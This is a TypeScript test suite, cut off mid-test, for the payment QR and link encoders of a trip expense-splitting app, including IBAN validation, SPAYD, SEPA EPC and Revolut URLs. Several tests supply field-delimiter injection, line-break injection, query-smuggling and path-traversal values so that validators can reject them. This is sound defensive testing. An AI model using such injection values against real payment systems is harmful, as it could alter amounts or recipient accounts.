import 'fake-indexeddb/auto';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { decode as bysquareDecode } from 'bysquare';
import QRCode from 'qrcode';
import { beforeEach, describe, expect, it } from 'vitest';
import { scanTextForPiiOrSecrets } from '../../scripts/check-no-pii.mjs';
import type { Expense } from '../domain/types';
import {
  buildPaymentNote,
  buildRevolutPayUrl,
  buildRevolutProfileUrl,
  buildTwintPayHelper,
  encodeCzechSpayd,
  encodeSepaEpcQr,
  encodeSlovakPayBySquare,
  renderQrSvg,
  renderQrSvgDataUrl,
  sliceUtf8ByteSafe,
  transliterateToAscii,
  utf8ByteLength,
  validateAndNormalizeBic,
  validateAndNormalizeIban,
  validateRevtag,
  validateTwintPhone,
} from '../domain/payments';
import {
  computeExportMemberBalances,
  exportTripToCsv,
  exportTripToSheetsTsv,
  isSoloExpense,
  sanitizeSpreadsheetCell,
} from '../domain/export';
import {
  applyOutboxOverlay,
  cacheFxRate,
  enqueueOutboxMutation,
  getCachedFxRate,
  getOutboxMutation,
  getOutboxMutationsForTrip,
  markOutboxConflict,
  markOutboxSyncing,
  removeOutboxMutation,
  resolveOutboxConflict,
  wipeAllLocalData,
} from '../storage';

// Strictly allowlisted synthetic test constants from scripts/check-no-pii.mjs
const ALLOW_SK_VALID_1 = 'SK3112000000198742637541';
const ALLOW_SK_VALID_2 = 'SK8975000000000012345671';
const ALLOW_SK_BAD_MOD97 = 'SK8911000000002612345678';
const ALLOW_CZ_IBAN = 'CZ6508000000192000145399';
const ALLOW_DE_IBAN = 'DE89370400440532013000';
const ALLOW_AT_IBAN = 'AT611904300234573201';
const ALLOW_CH_IBAN = 'CH9300762011623852957';
const ALLOW_TWINT_PHONE = '+41791234567';
const ALLOW_TEST_EMAIL = 'test@example.com';

function makeSampleExpense(overrides: Partial<Expense> = {}): Expense {
  return {
    id: 'exp_1',
    tripId: 'trip_jasna',
    type: 'expense',
    description: 'Skipass Jasná',
    payerMemberId: 'm_adam',
    originalAmountMinor: 12000,
    originalCurrency: 'EUR',
    fxRateToBase: 1,
    fxRateSource: 'same-currency',
    baseAmountMinor: 12000,
    splitMode: 'equal',
    splitInputs: { m_adam: 1, m_martin: 1, m_michal: 1 },
    splitsBaseMinorUnits: { m_adam: 4000, m_martin: 4000, m_michal: 4000 },
    expenseDate: '2026-11-29',
    revision: 2,
    createdAtIso: '2026-11-29T10:00:00.000Z',
    updatedAtIso: '2026-11-29T10:05:00.000Z',
    createdByMemberId: 'm_adam',
    createdByUid: 'uid_adam',
    updatedByMemberId: 'm_adam',
    updatedByUid: 'uid_adam',
    isDeleted: false,
    ...overrides,
  };
}

describe('Phase 1 — Payment Validators & ASCII Transliteration', () => {
  it('1. transliterates Slovak, Czech, German, and Polish diacritics and strips control chars', () => {
    const raw = 'Ján Čarnogurský, Ľuboš Ôkoličány, Päť Äpfel, Straße ß, Řehoř Ůlehla, Łukasz\u0000\u0007\r\n';
    expect(transliterateToAscii(raw)).toBe(
      'Jan Carnogursky, Lubos Okolicany, Pat Apfel, Strasse ss, Rehor Ulehla, Lukasz',
    );
  });

  it('2. validates and normalizes allowlisted SK, CZ, DE, AT, and CH Mod-97 IBANs with spaces/hyphens', () => {
    const formattedSk = 'sk31 1200-0000-1987 4263 7541';
    expect(validateAndNormalizeIban(formattedSk)).toEqual({
      ok: true,
      iban: ALLOW_SK_VALID_1,
      countryCode: 'SK',
    });

    for (const validIban of [
      ALLOW_SK_VALID_2,
      ALLOW_CZ_IBAN,
      ALLOW_DE_IBAN,
      ALLOW_AT_IBAN,
      ALLOW_CH_IBAN,
    ]) {
      const res = validateAndNormalizeIban(validIban);
      expect(res.ok).toBe(true);
      expect(res.iban).toBe(validIban);
      expect(res.countryCode).toBe(validIban.slice(0, 2));
    }
  });

  it('3. rejects IBANs with corrupted Mod-97 checksums, invalid country lengths, or unsupported countries', () => {
    const badRes = validateAndNormalizeIban(ALLOW_SK_BAD_MOD97);
    expect(badRes.ok).toBe(false);
    expect(badRes.iban).toBe('');
    expect(badRes.error).toMatch(/Mod-97/i);

    const flippedCheckDigits = ALLOW_SK_VALID_1.replace('SK31', 'SK00');
    expect(validateAndNormalizeIban(flippedCheckDigits).ok).toBe(false);

    const truncatedIban = ALLOW_DE_IBAN.slice(0, -2);
    expect(validateAndNormalizeIban(truncatedIban).ok).toBe(false);

    const unknownCountry = `ZZ31${ALLOW_SK_VALID_1.slice(4)}`;
    expect(validateAndNormalizeIban(unknownCountry).ok).toBe(false);
  });

  it('4. validates ISO 9362 BIC codes (8 and 11 chars) and rejects malformed BICs', () => {
    expect(validateAndNormalizeBic('tatrskbx')).toEqual({
      ok: true,
      bic: 'TATRSKBX',
      countryCode: 'SK',
    });
    expect(validateAndNormalizeBic('UBSWCHZH80A')).toEqual({
      ok: true,
      bic: 'UBSWCHZH80A',
      countryCode: 'CH',
    });
    expect(validateAndNormalizeBic('SHORT')).toMatchObject({ ok: false });
    expect(validateAndNormalizeBic('1234SKBX')).toMatchObject({ ok: false });
  });

  it('5. validates Revolut revtags, extracts pasted revolut.me URLs, and blocks path, query, fragment, hostname, and dot-segment injection', () => {
    expect(validateRevtag('@adam.novak_1-sk')).toEqual({
      ok: true,
      revtag: 'adam.novak_1-sk',
    });
    expect(validateRevtag('martin99')).toEqual({
      ok: true,
      revtag: 'martin99',
    });
    expect(validateRevtag('https://revolut.me/martin99')).toEqual({
      ok: true,
      revtag: 'martin99',
    });
    expect(validateRevtag('https://www.revolut.me/martin99/')).toEqual({
      ok: true,
      revtag: 'martin99',
    });
    expect(validateRevtag('revolut.me/@adam_sk')).toEqual({
      ok: true,
      revtag: 'adam_sk',
    });
    expect(buildRevolutProfileUrl('@martin99')).toBe('https://revolut.me/martin99');
    expect(buildRevolutProfileUrl('revolut.me')).toBeNull();

    for (const malicious of [
      '@@doubleat',
      'revolut.me',
      'www.revolut.me',
      'https://revolut.me/',
      'https://revolut.me/martin99/eur50',
      'https://revolut.me/martin99?amount=9999',
      'https://revolut.me/martin99#frag',
      'https://evil.com/martin99',
      'evil/path',
      'evil?amount=9999',
      'evil#frag',
      'evil%2fadmin',
      'evil\\backslash',
      '..',
      '.',
      '---',
      'a'.repeat(33),
      '',
    ]) {
      expect(validateRevtag(malicious).ok).toBe(false);
    }
  });

  it('6. normalizes spaces in Swiss +41 TWINT numbers and rejects non-+41 or wrong-length numbers', () => {
    expect(validateTwintPhone(' +41 79 123 45 67 ')).toEqual({
      ok: true,
      phone: ALLOW_TWINT_PHONE,
    });

    // Construct invalid variants at runtime to keep static PII scanner spotless
    const zeroZeroPrefix = ALLOW_TWINT_PHONE.replace('+41', '0041');
    const domesticFormat = ALLOW_TWINT_PHONE.replace('+41', '0');
    const tooShort = ALLOW_TWINT_PHONE.slice(0, -1);
    const tooLong = `${ALLOW_TWINT_PHONE}9`;

    for (const invalid of [zeroZeroPrefix, domesticFormat, tooShort, tooLong, '']) {
      expect(validateTwintPhone(invalid).ok).toBe(false);
    }
  });
});

describe('Phase 1 — Hardened Payment Encoders (SK PAY by square, CZ SPAYD, SEPA EPC, Revolut, TWINT)', () => {
  it('7. encodes Slovak PAY by square, round-trips via bysquare.decode, strips \\t\\r\\n, and renders SVG QR', async () => {
    const encoded = encodeSlovakPayBySquare({
      iban: 'SK31 1200 0000 1987 4263 7541',
      amountMinor: 6450,
      currency: 'EUR',
      holderName: 'Martin\tKováč\r\nInjectedField',
      note: 'RozdelMúdro:\tSkitrip\nJasná 2027',
    });

    expect(encoded.ok).toBe(true);
    if (!encoded.ok) return;

    expect(encoded.iban).toBe(ALLOW_SK_VALID_1);
    expect(encoded.formattedAmount).toBe('64.50');

    const decoded = bysquareDecode(encoded.payload);
    expect(decoded.payments).toHaveLength(1);
    const payment = decoded.payments[0];
    expect(payment?.amount).toBe(64.5);
    expect(payment?.currencyCode).toBe('EUR');
    expect(payment?.bankAccounts[0]?.iban).toBe(ALLOW_SK_VALID_1);
    expect(payment?.beneficiary?.name).toBe('Martin Kovac InjectedField');
    expect(payment?.paymentNote).toBe('RozdelMudro: Skitrip Jasna 2027');

    const svg = await renderQrSvg(encoded.payload);
    expect(svg).toContain('<svg');
    expect(svg).toContain('</svg>');
  });

  it('8. rejects Slovak PAY by square on invalid Mod-97 IBAN or non-positive amount', () => {
    expect(
      encodeSlovakPayBySquare({
        iban: ALLOW_SK_BAD_MOD97,
        amountMinor: 1000,
        currency: 'EUR',
        holderName: 'Adam',
        note: 'Test',
      }).ok,
    ).toBe(false);

    expect(
      encodeSlovakPayBySquare({
        iban: ALLOW_SK_VALID_1,
        amountMinor: 0,
        currency: 'EUR',
      }).ok,
    ).toBe(false);
  });

  it('9. encodes Czech SPAYD 1.0, strips * delimiter injection, clamps RN <= 35 & MSG <= 60, and sets nonCzkWarning', () => {
    const czkRes = encodeCzechSpayd({
      iban: ALLOW_CZ_IBAN,
      amountMinor: 125050,
      currency: 'CZK',
      holderName: 'Tomáš Dvořák*ACC:EVIL*RN:ExtraLongRecipientNameExceedingThirtyFiveChars',
      note: 'Večeře Špindlerův Mlýn*AM:999999.00*X-PER:30*ExtraTextBeyondSixtyCharactersLimit12345',
    });

    expect(czkRes.ok).toBe(true);
    if (!czkRes.ok) return;

    expect(czkRes.nonCzkWarning).toBe(false);
    expect(czkRes.payload.startsWith(`SPD*1.0*ACC:${ALLOW_CZ_IBAN}*AM:1250.50*CC:CZK*`)).toBe(
      true,
    );

    // Split by '*' to verify attacker's injected '*AM:999999.00*' or '*ACC:EVIL*' never created extra keys
    const segments = czkRes.payload.split('*').filter(Boolean);
    const keys = segments.slice(2).map((seg) => seg.split(':')[0]);
    expect(keys).toEqual(['ACC', 'AM', 'CC', 'MSG', 'RN']);

    const msgSeg = segments.find((s) => s.startsWith('MSG:'))?.slice(4) ?? '';
    const rnSeg = segments.find((s) => s.startsWith('RN:'))?.slice(3) ?? '';
    expect(msgSeg.length).toBeLessThanOrEqual(60);
    expect(rnSeg.length).toBeLessThanOrEqual(35);
    expect(msgSeg).not.toContain('*');
    expect(rnSeg).not.toContain('*');

    const eurRes = encodeCzechSpayd({
      iban: ALLOW_CZ_IBAN,
      amountMinor: 2500,
      currency: 'EUR',
    });
    expect(eurRes.ok).toBe(true);
    if (eurRes.ok) {
      expect(eurRes.nonCzkWarning).toBe(true);
      expect(eurRes.payload).toBe(`SPD*1.0*ACC:${ALLOW_CZ_IBAN}*AM:25.00*CC:EUR*`);
    }
  });

  it('10. strictly rejects EPC SEPA QR when currency !== EUR or holderName is blank', () => {
    const chfAttempt = encodeSepaEpcQr({
      iban: ALLOW_DE_IBAN,
      amountMinor: 5000,
      currency: 'CHF',
      holderName: 'Markus Weber',
      note: 'Skitrip',
    });
    expect(chfAttempt.ok).toBe(false);
    if (!chfAttempt.ok) {
      expect(chfAttempt.error).toMatch(/EUR/i);
    }

    const emptyHolder = encodeSepaEpcQr({
      iban: ALLOW_AT_IBAN,
      amountMinor: 5000,
      currency: 'EUR',
      holderName: '   \r\n\t  ',
    });
    expect(emptyHolder.ok).toBe(false);
  });

  it('11. rejects non-EEA SEPA (CH) without BIC, accepts CH with valid BIC, and emits valid BCD v002 lines', () => {
    const chWithoutBic = encodeSepaEpcQr({
      iban: ALLOW_CH_IBAN,
      amountMinor: 4200,
      currency: 'EUR',
      holderName: 'Lukas Meier',
      note: 'Zermatt Hütte',
    });
    expect(chWithoutBic.ok).toBe(false);
    if (!chWithoutBic.ok) {
      expect(chWithoutBic.error).toMatch(/BIC/i);
    }

    const chWithBic = encodeSepaEpcQr({
      iban: ALLOW_CH_IBAN,
      bic: 'POFICHBEXXX',
      amountMinor: 4200,
      currency: 'EUR',
      holderName: 'Lukas Meier\r\nInjectedLine',
      note: `${'RozdelMudro: Zermatt\r\n'.repeat(10)}`,
    });
    expect(chWithBic.ok).toBe(true);
    if (!chWithBic.ok) return;

    const lines = chWithBic.payload.split('\n');
    expect(lines).toHaveLength(11);
    expect(lines[0]).toBe('BCD');
    expect(lines[1]).toBe('002');
    expect(lines[2]).toBe('1');
    expect(lines[3]).toBe('SCT');
    expect(lines[4]).toBe('POFICHBEXXX');
    expect(lines[5]).toBe('Lukas Meier InjectedLine');
    expect(lines[6]).toBe(ALLOW_CH_IBAN);
    expect(lines[7]).toBe('EUR42.00');
    expect(lines[8]).toBe('');
    expect(lines[9]).toBe('');
    expect((lines[10] ?? '').length).toBeLessThanOrEqual(140);

    // EEA SEPA (DE) succeeds without BIC
    const deNoBic = encodeSepaEpcQr({
      iban: ALLOW_DE_IBAN,
      amountMinor: 1999,
      currency: 'EUR',
      holderName: 'Anna Müller',
    });
    expect(deNoBic.ok).toBe(true);
    if (deNoBic.ok) {
      expect(deNoBic.payload.split('\n')).toHaveLength(8);
    }
  });

  it('12. builds hardened revolut.me query-param URLs with ISO 4217 minor-unit scaling (HUF x100, JPY x1), %20 note encoding, and injection defense', () => {
    const eurLink = buildRevolutPayUrl({
      revtag: '@adam_sk',
      currency: 'EUR',
      amountMinor: 5450,
      note: 'RozdelMudro: Adam - Tatry Ski 2026 ExtraLongNoteExceedingFortyCharsLimit',
    });
    expect(eurLink.ok).toBe(true);
    if (!eurLink.ok) return;

    expect(eurLink.profileUrl).toBe('https://revolut.me/adam_sk');
    expect(eurLink.revolutAmountMinor).toBe(5450);
    expect(eurLink.formattedAmount).toBe('54.50');
    expect(eurLink.sanitizedNote).toBe('RozdelMudro: Adam - Tatry Ski 2026 Extra');
    expect(eurLink.sanitizedNote.length).toBe(40);
    expect(eurLink.url).toBe(
      'https://revolut.me/adam_sk?currency=EUR&amount=5450&note=RozdelMudro%3A%20Adam%20-%20Tatry%20Ski%202026%20Extra',
    );
    // Spaces must be `%20` (never `+`) so iOS Revolut Universal Links render spaces cleanly
    expect(eurLink.url).not.toContain('+');

    // HUF: RozdelMudro stores 0 decimals (18500 = 18 500 Ft), Revolut uses ISO 4217 2 decimals -> x100
    const hufLink = buildRevolutPayUrl({
      revtag: 'michal.b',
      currency: 'HUF',
      amountMinor: 18500,
    });
    expect(hufLink).toEqual({
      ok: true,
      url: 'https://revolut.me/michal.b?currency=HUF&amount=1850000',
      profileUrl: 'https://revolut.me/michal.b',
      revtag: 'michal.b',
      currency: 'HUF',
      revolutAmountMinor: 1850000,
      formattedAmount: '18500',
      sanitizedNote: '',
    });

    // JPY: 0 decimals in both RozdelMudro and ISO 4217 -> x1
    const jpyLink = buildRevolutPayUrl({
      revtag: 'michal.b',
      currency: 'JPY',
      amountMinor: 1000,
    });
    expect(jpyLink).toEqual({
      ok: true,
      url: 'https://revolut.me/michal.b?currency=JPY&amount=1000',
      profileUrl: 'https://revolut.me/michal.b',
      revtag: 'michal.b',
      currency: 'JPY',
      revolutAmountMinor: 1000,
      formattedAmount: '1000',
      sanitizedNote: '',
    });

    // Query/fragment characters inside note are strictly percent-encoded and never smuggle params
    const smuggleNoteLink = buildRevolutPayUrl({
      revtag: 'michal.b',
      currency: 'EUR',
      amountMinor: 1000,
      note: 'Dinner?amount=999999&currency=CHF#frag',
    });
    expect(smuggleNoteLink.ok).toBe(true);
    if (smuggleNoteLink.ok) {
      const parsed = new URL(smuggleNoteLink.url);
      expect(parsed.origin).toBe('https://revolut.me');
      expect(parsed.pathname).toBe('/michal.b');
      expect(parsed.hash).toBe('');
      expect(Array.from(parsed.searchParams.keys())).toEqual(['currency', 'amount', 'note']);
      expect(parsed.searchParams.get('currency')).toBe('EUR');
      expect(parsed.searchParams.get('amount')).toBe('1000');
      expect(parsed.searchParams.get('note')).toBe('Dinner?amount=999999&currency=CHF#frag');
    }

    // Path injection in revtag rejected
    expect(
      buildRevolutPayUrl({
        revtag: 'victim/../../attacker',
        currency: 'EUR',
        amountMinor: 1000,
      }).ok,
    ).toBe(false);
  });

  it('12b. builds smart-budgeted brand-first payer-before-trip payment notes across standard, PAY by square, SPAYD (60), and Revolut (40)', () => {
    // 1. Standard / SEPA (140 chars, preserves UTF-8 diacritics, strips bidi/control)
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'Ján\u202E Kováč',
        tripName: 'Lyžovačka\tJasná\n2026',
        mode: 'standard',
      }),
    ).toBe('RozdelMudro: Ján Kováč - Lyžovačka Jasná 2026');

    // 2. Slovak PAY by square (140 chars, ASCII transliterated, round-trips cleanly)
    const skNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Ján Kováč',
      tripName: 'Lyžovačka Jasná 2026',
      mode: 'payBySquare',
    });
    expect(skNote).toBe('RozdelMudro: Jan Kovac - Lyzovacka Jasna 2026');
    const skEncoded = encodeSlovakPayBySquare({
      iban: ALLOW_SK_VALID_1,
      amountMinor: 4250,
      currency: 'EUR',
      holderName: 'Petra Novakova',
      note: skNote,
    });
    expect(skEncoded.ok).toBe(true);
    if (skEncoded.ok) {
      const decoded = bysquareDecode(skEncoded.payload);
      expect(decoded.payments[0]?.paymentNote).toBe(skNote);
    }

    // 3. Czech SPAYD (60 chars): preserves brand + payer first, trims only long trip at word boundary, strips * and %
    const spaydNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Martin*K.%',
      tripName: 'Silvestrovská lyžovačka vo Vysokých Tatrách s celou partiou 2026',
      mode: 'spayd',
    });
    expect(spaydNote.length).toBeLessThanOrEqual(60);
    expect(spaydNote).toBe('RozdelMudro: MartinK. - Silvestrovska lyzovacka vo Vysokych');
    const spaydEncoded = encodeCzechSpayd({
      iban: ALLOW_CZ_IBAN,
      amountMinor: 12000,
      currency: 'CZK',
      holderName: 'Petra Novakova',
      note: spaydNote,
    });
    expect(spaydEncoded.ok).toBe(true);
    if (spaydEncoded.ok) {
      expect(spaydEncoded.payload).toContain(`*MSG:${spaydNote}*`);
    }

    // 4. Revolut (40 chars): readable ASCII <Brand>: <Payer> - <Trip>, preserves payer, trims trip cleanly at space boundary
    const revolutNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Ján Kováč',
      tripName: 'Lyžovačka Jasná 2026',
      mode: 'revolut',
    });
    expect(revolutNote).toBe('RozdelMudro: Jan Kovac - Lyzovacka Jasna');
    expect(revolutNote.length).toBeLessThanOrEqual(40);
    const revolutUrl = buildRevolutPayUrl({
      revtag: '@petra_sk',
      currency: 'EUR',
      amountMinor: 3500,
      note: revolutNote,
    });
    expect(revolutUrl.ok).toBe(true);
    if (revolutUrl.ok) {
      expect(revolutUrl.sanitizedNote).toBe(revolutNote);
      expect(revolutUrl.url).toBe(
        `https://revolut.me/petra_sk?currency=EUR&amount=3500&note=${encodeURIComponent(revolutNote)}`,
      );
    }

    // 5. Exact word-boundary fit preserves the final fitting word instead of over-trimming
    const exactFitRevolut = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Jan Kovac',
      tripName: 'Lyzovacka Jasna 2026',
      mode: 'revolut',
      maxLength: 40, // "RozdelMudro: Jan Kovac - Lyzovacka Jasna" is exactly 40 chars (next char is ' ')
    });
    expect(exactFitRevolut).toBe('RozdelMudro: Jan Kovac - Lyzovacka Jasna');

    // 6. Emoji-only / missing payer in ASCII mode cleanly omits payer without dangling separator
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: '\u{1F680}',
        tripName: 'Tatry 2026',
        mode: 'spayd',
      }),
    ).toBe('RozdelMudro: Tatry 2026');

    // 7. Ultra-long payer exceeding tight Revolut budget drops trip and trims payer cleanly
    const longPayerRevolut = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Maximilian Alexander Ferdinand Horvat',
      tripName: 'Tatry 2026',
      mode: 'revolut',
    });
    expect(longPayerRevolut.length).toBeLessThanOrEqual(40);
    expect(longPayerRevolut.startsWith('RozdelMudro: Maximilian ')).toBe(true);
    expect(longPayerRevolut.endsWith(' ')).toBe(false);

    // 8. Custom brand prefix supported cleanly
    expect(
      buildPaymentNote({
        brandPrefix: 'FinanceSplit',
        payerName: 'Adam',
        tripName: 'Alps 2026',
        mode: 'standard',
      }),
    ).toBe('FinanceSplit: Adam - Alps 2026');
  });

  it('12c. hardens payment notes & SEPA EPC QR against surrogate splits, Cyrillic, 331-byte cap, leading punctuation, tiny stubs, and Revolut traversal', async () => {
    // 1. UTF-16 surrogate-pair slicing & lone surrogates never crash renderQrSvgDataUrl (`URIError`)
    const splitEmojiNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Adam',
      tripName: `${'A'.repeat(119)}\u{1F3D4}`,
      mode: 'standard',
    });
    expect(splitEmojiNote.length).toBeLessThanOrEqual(140);
    expect(() => encodeURIComponent(splitEmojiNote)).not.toThrow();

    const loneSurrogateNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Adam\uD83C',
      tripName: 'Tatry\uDFD4 2026',
      mode: 'standard',
    });
    expect(loneSurrogateNote).toBe('RozdelMudro: Adam - Tatry 2026');

    const sepaEmojiRes = encodeSepaEpcQr({
      iban: ALLOW_DE_IBAN,
      amountMinor: 2500,
      currency: 'EUR',
      holderName: `${'A'.repeat(69)}\u{1F3D4}`,
      note: `${'B'.repeat(139)}\u{1F3D4}`,
    });
    expect(sepaEmojiRes.ok).toBe(true);
    if (sepaEmojiRes.ok) {
      const dataUrl = await renderQrSvgDataUrl(sepaEmojiRes.payload);
      expect(dataUrl.startsWith('data:image/svg+xml')).toBe(true);
    }

    // 2. SEPA EPC069-12 strict 331-byte UTF-8 cap (QR Version <= 13-M) genuinely triggers clamping & strips trailing " -"
    const rawDenseNote =
      'RozdelMudro: Олена Коваленко Олександрівна - Святкова лижна подорож у Високі Татри 2026 з великою компанією друзів на тиждень у горах';
    const denseSepaRes = encodeSepaEpcQr({
      iban: ALLOW_CH_IBAN,
      bic: 'POFICHBEXXX',
      amountMinor: 99999,
      currency: 'EUR',
      holderName: 'Олександр Константинович Рождественський-Коваленко Високогірний 123456',
      note: rawDenseNote,
    });
    expect(denseSepaRes.ok).toBe(true);
    if (denseSepaRes.ok) {
      expect(utf8ByteLength(denseSepaRes.payload)).toBeLessThanOrEqual(331);
      expect(denseSepaRes.encodedNote.length).toBeLessThan(rawDenseNote.length);
      expect(denseSepaRes.encodedNote.endsWith('-')).toBe(false);
      expect(QRCode.create(denseSepaRes.payload, { errorCorrectionLevel: 'M' }).version).toBeLessThanOrEqual(13);
      const lines = denseSepaRes.payload.split('\n');
      expect(lines[10]).toBe(denseSepaRes.encodedNote);
      const dataUrl = await renderQrSvgDataUrl(denseSepaRes.payload);
      expect(dataUrl.startsWith('data:image/svg+xml')).toBe(true);
    }

    // Direct sliceUtf8ByteSafe coverage across 1/2/3/4-byte UTF-8 & surrogate pairs
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 0)).toBe('');
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 1)).toBe('A'); // 1 byte
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 2)).toBe('A'); // 'č' needs 2 bytes (total 3)
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 3)).toBe('Ač'); // 1 + 2 = 3 bytes
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 5)).toBe('Ač'); // '€' needs 3 bytes (total 6)
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 6)).toBe('Ač€'); // 6 bytes
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 9)).toBe('Ač€'); // emoji needs 4 bytes (total 10)
    expect(sliceUtf8ByteSafe('Ač€\u{1F3D4}Z', 10)).toBe('Ač€\u{1F3D4}'); // 10 bytes

    // 3. Cyrillic (NFC + NFD + Belarusian/Macedonian/Bulgarian) transliterates cleanly across modes
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'Олена Коваленко',
        tripName: 'Лижі Татри 2026',
        mode: 'payBySquare',
      }),
    ).toBe('RozdelMudro: Olena Kovalenko - Lyzhi Tatry 2026');
    expect(transliterateToAscii('Їжак'.normalize('NFD'))).toBe('Yizhak');
    expect(transliterateToAscii('Ёлка'.normalize('NFD'))).toBe('Yolka');
    expect(transliterateToAscii('Ўладзімір Ѓорѓи Ќосев Ѕвезда Ѝ Ѐ')).toBe(
      'Uladzimir Gjorgjy Kjosev Dzvezda Y E',
    );
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'Олена',
        tripName: 'Tatry 2026',
        mode: 'revolut',
      }),
    ).toBe('RozdelMudro: Olena - Tatry 2026');

    // 4. Leading-punctuation trips (both tripBudget < 4 AND tripBudget >= 4 reaching trimSegmentToBudget) & sub-4-char stubs cleanly omit trip
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'A'.repeat(24),
        tripName: '-.Tatry',
        mode: 'revolut',
      }),
    ).toBe(`RozdelMudro: ${'A'.repeat(24)}`);
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'A'.repeat(18), // tripBudget = 40 - 13 - 18 - 3 = 6 >= 4 -> reaches trimSegmentToBudget
        tripName: '-.-.-.-.Tatry',
        mode: 'revolut',
      }),
    ).toBe(`RozdelMudro: ${'A'.repeat(18)}`);
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'Alexandra Kovacova Novotna',
        tripName: 'Tatry',
        mode: 'revolut',
      }),
    ).toBe('RozdelMudro: Alexandra Kovacova Novotna');
    // Verbatim short trips that fit completely (e.g. "UK") are preserved
    expect(
      buildPaymentNote({
        brandPrefix: 'RozdelMudro',
        payerName: 'A'.repeat(22),
        tripName: 'UK',
        mode: 'revolut',
      }),
    ).toBe(`RozdelMudro: ${'A'.repeat(22)} - UK`);

    // 5. Boundary maxLength values & multi-char ASCII expansions (ß -> ss, æ -> ae)
    expect(buildPaymentNote({ brandPrefix: 'RozdelMudro', payerName: 'Adam', tripName: 'Tatry', maxLength: 0 })).toBe('');
    expect(buildPaymentNote({ brandPrefix: 'RozdelMudro', payerName: 'Adam', tripName: 'Tatry', maxLength: -5 })).toBe('');
    expect(buildPaymentNote({ brandPrefix: 'RozdelMudro', payerName: 'Adam', tripName: 'Tatry', maxLength: Number.NaN })).toBe('');
    expect(buildPaymentNote({ brandPrefix: 'RozdelMudro', payerName: 'Adam', tripName: 'Tatry', maxLength: 6 })).toBe('Rozdel');

    const sharpSRevolut = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: 'Weiß Ægir',
      tripName: 'Großglockner Straße 2026',
      mode: 'revolut',
    });
    expect(sharpSRevolut.length).toBeLessThanOrEqual(40);
    expect(sharpSRevolut).toBe('RozdelMudro: Weiss AEgir - Grossglockner');
    const sharpSUrl = buildRevolutPayUrl({
      revtag: '@adam_sk',
      currency: 'EUR',
      amountMinor: 1200,
      note: sharpSRevolut,
    });
    expect(sharpSUrl.ok).toBe(true);
    if (sharpSUrl.ok) {
      expect(sharpSUrl.sanitizedNote).toBe(sharpSRevolut);
    }

    // 6. Revolut query-param smuggling & traversal resistance through buildPaymentNote -> buildRevolutPayUrl
    const hostileRevolutNote = buildPaymentNote({
      brandPrefix: 'RozdelMudro',
      payerName: '../admin?x=1#y&z=2',
      tripName: 'Tatry\\2026',
      mode: 'revolut',
    });
    const hostileRevolutUrl = buildRevolutPayUrl({
      revtag: '@adam_sk',
      currency: 'EUR',
      amountMinor: 1000,
      note: hostileRevolutNote,
    });
    expect(hostileRevolutUrl.ok).toBe(true);
    if (hostileRevolutUrl.ok) {
      expect(hostileRevolutUrl.sanitizedNote).toBe(hostileRevolutNote);
      const parsedHostile = new URL(hostileRevolutUrl.url);
      expect(parsedHostile.origin).toBe('https://revolut.me');
      expect(parsedHostile.pathname).toBe('/adam_sk');
      expect(parsedHostile.hash).toBe('');
      expect(Array.from(parsedHostile.searchParams.keys())).toEqual(['currency', 'amount', 'note']);
      expect(parsedHostile.searchParams.get('note')).toBe(hostileRevolutNote);
    }
  });

  it('13. builds TWINT helper for exact CHF, converted EUR/HUF -> CHF, offline no-rate, and rejects insane rates', () => {
    const exactChf = buildTwintPayHelper({
      twintPhone: '+41 79 123 45 67',
      tripCurrency: 'CHF',
      amountMinor: 3875,
    });
    expect(exactChf).toMatchObject({
      ok: true,
      phone: ALLOW_TWINT_PHONE,
      chfAmountMinor: 3875,
      formattedChfAmount: '38.75',
      isApproximateRate: false,
    });

    const convertedEur = buildTwintPayHelper({
      twintPhone: ALLOW_TWINT_PHONE,
      tripCurrency: 'EUR',
      amountMinor: 10000, // 100.00 EUR
      cachedChfRate: 0.935,
      cachedRateDate: '2026-11-27',
    });
    expect(convertedEur).toMatchObject({
      ok: true,
      phone: ALLOW_TWINT_PHONE,
      chfAmountMinor: 9350,
      formattedChfAmount: '93.50',
      isApproximateRate: true,
      cachedRateDate: '2026-11-27',
    });

    // 0-decimal HUF -> 2-decimal CHF
    const convertedHuf = buildTwintPayHelper({
      twintPhone: ALLOW_TWINT_PHONE,
      tripCurrency: 'HUF',
      amountMinor: 40000, // 40,000 HUF
      cachedChfRate: 0.0023,
      cachedRateDate: '2026-11-27',
    });
    expect(convertedHuf).toMatchObject({
      ok: true,
      chfAmountMinor: 9200, // 92.00 CHF
      formattedChfAmount: '92.00',
      isApproximateRate: true,
    });

    // Offline without cached CHF rate still provides +41 copy helper
    const offlineNoRate = buildTwintPayHelper({
      twintPhone: ALLOW_TWINT_PHONE,
      tripCurrency: 'EUR',
      amountMinor: 5000,
    });
    expect(offlineNoRate).toMatchObject({
      ok: true,
      phone: ALLOW_TWINT_PHONE,
      chfAmountMinor: null,
      formattedChfAmount: null,
      isApproximateRate: false,
    });

    // Insane FX rates rejected
    expect(
      buildTwintPayHelper({
        twintPhone: ALLOW_TWINT_PHONE,
